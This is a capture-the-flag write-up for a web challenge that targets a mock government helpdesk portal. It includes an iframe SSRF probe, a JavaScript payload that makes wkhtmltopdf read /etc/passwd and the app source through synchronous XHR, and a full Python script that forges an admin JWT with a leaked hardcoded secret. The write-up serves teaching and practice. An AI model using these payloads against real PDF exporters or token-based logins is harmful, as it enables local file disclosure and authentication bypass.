# raijin gov — web

Author / Team: niggæ  
Category: web  
Difficulty: grey-box  
Points: 500  

---

## 1. Challenge Overview

the admin login response is where this started to look interesting. it came back with a signed token whose payload already said `role: "admin"`, but `mfa_verified` was `false`. so the role was trusted, and the MFA check was the only gate left. if i could sign my own token, one flipped boolean would open the admin side.

raijin gov was a grey-box web challenge from Raijin CTF 2026. the target was a government helpdesk portal with a public landing page, a ticket system, document downloads, and an admin area. the challenge text was short:

> Grey-Box Challenge
>
> Just pentest till you get it.
>
> Intended or Unintended

the handout included a regular user and an admin account, so i did not need to guess a login. the goal was to reach the admin side and recover the flag.

![raijin reviews the republic's it requests](Raijin_Reviews_the_Republics_IT_Requests.png)

the landing page looked normal enough, so the helpdesk was the first stop.

![the live raijin government portal](images/01-portal-home.png)

## 2. Initial Analysis

i logged in as the regular user `j.reyes` first, and the response body was:

```json
{"message":"Login successful","token":"<jwt>","user":{"department":"Records Division","full_name":"Jericho Reyes","id":2,"role":"user","username":"j.reyes"}}
```

its payload decoded to:

```json
{"sub":"2","username":"j.reyes","role":"user","mfa_verified":true,"iat":1796326683,"exp":1796333883}
```

the admin login answered with a different shape, an OTP notice plus a token:

```json
{"message":"OTP has been sent to your registered email and mobile number.","mfa_required":true,"mfa_verified":false,"token":"<jwt>"}
```

and its payload said:

```json
{"sub":"1","username":"admin","role":"admin","mfa_verified":false,"iat":1796326683,"exp":1796333883}
```

both tokens shared the same `iat` and `exp`. the lifetime worked out to `1796333883 - 1796326683 = 7200` seconds, two hours. the part worth staring at was that the admin token already had `role: "admin"`, so the role was not the claim to forge. the only missing piece was `mfa_verified`, which the login response reported as `false`. flip that boolean, recompute the signature, and the gate should open.

## 3. Methodology

the token itself was an HS256 JWT. the header decoded to:

```json
{"alg":"HS256","typ":"JWT"}
```

an HS256 JWT is three parts:

```text
signing_input = b64url(header_json) + "." + b64url(payload_json)
signature     = b64url(HMAC-SHA256(key, signing_input))
token         = signing_input + "." + signature
```

`b64url` is URL-safe base64 with the trailing `=` padding removed. the signature covers the two encoded segments, so it is pinned to the exact header and payload bytes. verification is just the reverse: split on `.`, recompute the HMAC over the first two segments, compare it with the third. the payload is not encrypted, only authenticated. since `mfa_verified` sits inside the payload, turning `false` into `true` changes `signing_input` and kills the original signature. without the key, the server rejects the edited token. so the signing key became the target, not the OTP form.

the new-ticket form offered the first nudge. under the message box it said: "You may include HTML formatting for better readability." the view-ticket page also had an Export PDF button, and [export_headers.txt](export_headers.txt) showed the response was a real PDF:

```text
HTTP/1.1 200 OK
Content-Disposition: inline; filename=TKT-0040_report.pdf
Content-Type: application/pdf
Content-Length: 24506
```

put together, the exporter was probably rendering the ticket as a browser page and printing that, not building a PDF from plain text. if so, HTML in a ticket would run through a browser engine, and browser engines can sometimes read more than the app intends.

server-side template injection was the first thing to try:

```text
HELLO {{7*7}} ${7*7} <%=7*7%> UNIQUE9Z7
```

[export_probe.pdf](export_probe.pdf) kept every marker literal, so the simple template engines were out.

![the template probe staying literal](images/07-template-probe.png)

next came real HTML with a frame in it:

```html
<h1>HTMLTESTHEAD</h1>
<b>BOLDTEST</b>
<iframe src="http://127.0.0.1:5600/api/debug/config"></iframe>
```

[html_probe.pdf](html_probe.pdf) rendered the markup and showed a connection-refused error for `http://127.0.0.1:5600/api/debug/config`, footer included: `QtNetwork Error 1`. so the exporter was a browser engine with network access.

![the html probe rendering with a connection refused frame](images/08-html-probe.png)

the saved PDF metadata confirmed the renderer:

```bash
pdfinfo export_probe.pdf | grep -E '^(Creator|Producer):'
Creator:         wkhtmltopdf 0.12.6
Producer:        Qt 5.15.8
```

`wkhtmltopdf` uses Qt WebKit and runs JavaScript, so script execution was the obvious next test.

i also used iframes to map internal hosts. [ssrf_matrix.pdf](ssrf_matrix.pdf) tried loopback ports, the docker gateway, and `host.docker.internal`; most attempts were connection refused or host not found. a dump of user rows with 64-character hex hashes went nowhere either, since the cracking run returned `{}`. the renderer stayed the better surface.

## 4. Exploitation / Solution

### script execution and local file read

a ticket message with a script marker produced `JSWORKS_A` in [js1.pdf](js1.pdf), and a second marker in [js2.pdf](js2.pdf) confirmed it was not a fluke. the marker was written into the page by script, for example:

```html
<script>document.write('JSWORKS_A')</script>
```

so JavaScript ran during the export. the ticket flow was:

```text
POST /api/tickets {"subject":"js file probe","message":"<script>...</script>","priority":"HIGH"} -> TKT-0052
POST /api/tickets/52/export -> application/pdf
```

the export landed in [jsfile.pdf](jsfile.pdf).

a quick XHR to the internal status endpoint came back with:

```text
##STAT5000 STATUS 200
{"cache":"redis (connected)","database":"connected","debug_mode":false,"environment":"production",
 "status":"ok","version":"1.2.0","workers":4}
```

so the renderer had network access from inside the container. the saved probe was `jsxhr.pdf`.

the file read used synchronous XHR. the exact ticket payload was not saved, but the working shape was:

```html
<script>
function grab(path) {
  var x = new XMLHttpRequest();
  x.open('GET', path, false);
  try { x.send(); return x.responseText; }
  catch (e) { return 'ERR ' + e; }
}
document.write('<pre>##PASSWD ' + grab('file:/etc/passwd') + '</pre>');
document.write('<pre>##APP ' + grab('<flask app path>') + '</pre>');
</script>
```

the `false` makes the request synchronous, so `responseText` is ready before `document.write` runs. the renderer allowed `file:` reads from the ticket page, so its origin could reach local files. an iframe pointed at a local file was blocked in a later check with `Frame load interrupted by policy change` and `WebKit Error 102`, but the XHR path returned content.

[jsfile.pdf](jsfile.pdf) came back with `/etc/passwd` and part of the Flask source:

```text
START
##PASSWD STATUS 0
root:x:0:0:root:/root:/bin/bash
daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin
...
##APP STATUS 0
import os, sqlite3, hashlib, time, datetime, subprocess, tempfile, json, re, random, string
from flask import (Flask, request, jsonify, send_from_directory, g,
                   make_response, redirect, url_for, send_file, abort)
...
JWT_SECRET = os.environ.get("JWT_SECRET", "<hardcoded fallback>")
FLAG = os.environ.get("FLAG", "FLAG_NOT_SET")
...
##OTP STATUS 0
##FLAG STATUS 0
##APPFLAG STATUS 0
```

the local environment read gave nothing useful, and the source only showed `FLAG = os.environ.get("FLAG", "FLAG_NOT_SET")`, so the flag was not in a file the renderer could read. the important line was `JWT_SECRET`. `os.environ.get` returns the fallback only when `JWT_SECRET` is absent. i signed a test token with the fallback, the admin endpoint accepted it, and that proved the fallback was live.

![the exported pdf leaking /etc/passwd and the app source](images/06-source-leak-p1.png)

### forging the admin token

the saved forged token had the admin payload with one boolean flipped:

```json
{"sub":"1","username":"admin","role":"admin","mfa_verified":true,"iat":1796327395,"exp":1796334595}
```

`exp` was still `7200` seconds after `iat`, and the script below uses `now` and `now + 7200` to make the same shape.

the process:

```text
h = b64url({"alg":"HS256","typ":"JWT"})
p = b64url(payload_json)
sig = b64url(HMAC-SHA256(fallback_key, h + "." + p))
token = h + "." + p + "." + sig
```

`b64url` is URL-safe base64 with `=` padding stripped. the header and payload were serialized without spaces, matching the compact form the server issued. the saved script was basically this:

```python
import base64, hmac, hashlib, json, time, urllib.request

BASE = "http://<host>:5600"
SECRET = b"<hardcoded fallback from the leaked app source>"

def b64(b):
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

now = int(time.time())
header = {"alg": "HS256", "typ": "JWT"}
payload = {
    "sub": "1",
    "username": "admin",
    "role": "admin",
    "mfa_verified": True,
    "iat": now,
    "exp": now + 7200,
}
h = b64(json.dumps(header, separators=(",", ":")).encode())
p = b64(json.dumps(payload, separators=(",", ":")).encode())
sig = b64(hmac.new(SECRET, (h + "." + p).encode(), hashlib.sha256).digest())
token = h + "." + p + "." + sig

req = urllib.request.Request(
    BASE + "/api/admin/stats",
    headers={"Authorization": "Bearer " + token},
)
data = json.load(urllib.request.urlopen(req, timeout=15))
print(json.dumps(data, indent=2))
```

`separators=(",", ":")` matters here. JSON whitespace changes the payload bytes, which changes `p` and therefore the signing input. the server recomputes the HMAC over `h + "." + p`, so the script has to match the same encoding.

`/api/admin/stats` answered `200` instead of an MFA error:

```json
{
  "locked_accounts": 0,
  "open_tickets": 50,
  "quarterly_compliance_flag": "<flag>",
  "total_users": 13
}
```

the admin check passed because the signature verified with the fallback, and the payload said `role: "admin"` with `mfa_verified: true`. the flag was in `quarterly_compliance_flag`, not in the ticket database.

## 5. Flag

after the forged token was accepted, `/api/admin/stats` returned the compliance field. the captured response is in [admin_stats.txt](admin_stats.txt), and the extracted value is in [flag.txt](flag.txt). both show the same unusual delimiters. the exact verified flag is:

```text
RAIJIN[g0v_p0rt4l_pwn3d_2026}
```

## 6. Lessons Learned

the PDF export taught the big one. `Content-Type: application/pdf` did not tell me the ticket was rendered as HTML, but the hint, the rendered markup, and `Creator: wkhtmltopdf 0.12.6` did. next time i would run `pdfinfo` early and test a script marker and a local-file XHR before scanning internal hosts. the iframe path to a local file was blocked while synchronous XHR returned content, so trying both sooner would have saved time.

the JWT side was the other lesson. the login token already had `role: "admin"`, the MFA claim was the only gate, and the signing key was a hardcoded fallback in the source. once the key was known, changing `mfa_verified` from `false` to `true` and recomputing the HMAC was enough. a token claim is only as trustworthy as the key behind it, and `os.environ.get("JWT_SECRET", fallback)` is a dangerous pattern because it silently uses a known value when the environment is misconfigured.

the wrong turns were the template syntax probe, the internal-host scan, and the password cracking. the template payload stayed literal, the host scan mostly returned connection refused, and the user hashes did not crack (`{}`). OTP brute force, the profile webhook, and the upload path never got tested as exfiltration channels, so those remain open questions. the flag delimiters also mattered: the stored value opens with a square bracket and closes with a brace, so i copied the exact spelling from the captured response instead of normalizing it.

## 7. References

- [wkhtmltopdf](https://wkhtmltopdf.org/)
- [PyJWT documentation](https://pyjwt.readthedocs.io/)
- [Flask documentation](https://flask.palletsprojects.com/)
- [PortSwigger: JWT attacks](https://portswigger.net/web-security/jwt)
